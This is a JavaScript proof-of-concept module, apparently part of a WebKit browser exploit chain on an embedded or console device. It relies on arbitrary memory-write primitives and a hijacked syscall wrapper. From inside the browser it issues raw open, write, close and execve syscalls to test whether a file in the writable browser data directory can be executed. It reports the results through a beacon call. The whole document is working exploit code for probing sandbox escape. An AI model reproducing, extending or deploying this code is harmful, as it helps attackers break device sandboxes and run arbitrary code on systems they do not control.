// probe262 — can we execve a file in the writable WebKit data dir?
// R0: open(path, O_RDWR|O_CREAT, 0700) -> fd
// R1: write(fd, "AAAA") + close(fd)
// R2: execve(path, argv, envp)
//   ENOEXEC (8) -> execve reached the ELF loader (new surface)
//   EACCES (13) -> mount noexec / no x bit
//   EPERM (1)   -> sandbox blocks execve
const P262_PATH = '/user/system/webkit/webbrowser/p262_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P262_path = 0, P262_msg = 0, P262_argv = 0, P262_envp = 0, P262_av0 = 0;
let P262_open = -2, P262_write = -2, P262_close = -2, P262_exec = -2;

function P262_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P262_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P262_i64(i) {
  const v = P262_prev(i);
  return v === null ? -2 : Number(v);
}
function poc_prepare() {
  P262_path = P262_str(P262_PATH);
  P262_msg = P262_str('AAAA');
  P262_av0 = P262_str('x');
  P262_argv = malloc(16);
  write64(P262_argv, P262_av0);
  write64(P262_argv + 8, 0);
  P262_envp = malloc(8);
  write64(P262_envp, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P262_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fd = P262_i64(1);
    return [
      { rax: 4, address: t.syscall_wrapper, args: [fd, P262_msg, 4], tag: 'write' },
      { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  return [
    { rax: 59, address: t.syscall_wrapper, args: [P262_path, P262_argv, P262_envp], tag: 'execve' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 0) P262_open = P262_i64(1);
  if (round === 1) { P262_write = P262_i64(1); P262_close = P262_i64(2); }
  if (round === 2) P262_exec = P262_i64(1);
  return round + 1 >= 3;
}
function poc_finish() {
  beacon('P262', `open=${P262_open}|write=${P262_write}|close=${P262_close}|exec=${P262_exec}`);
}
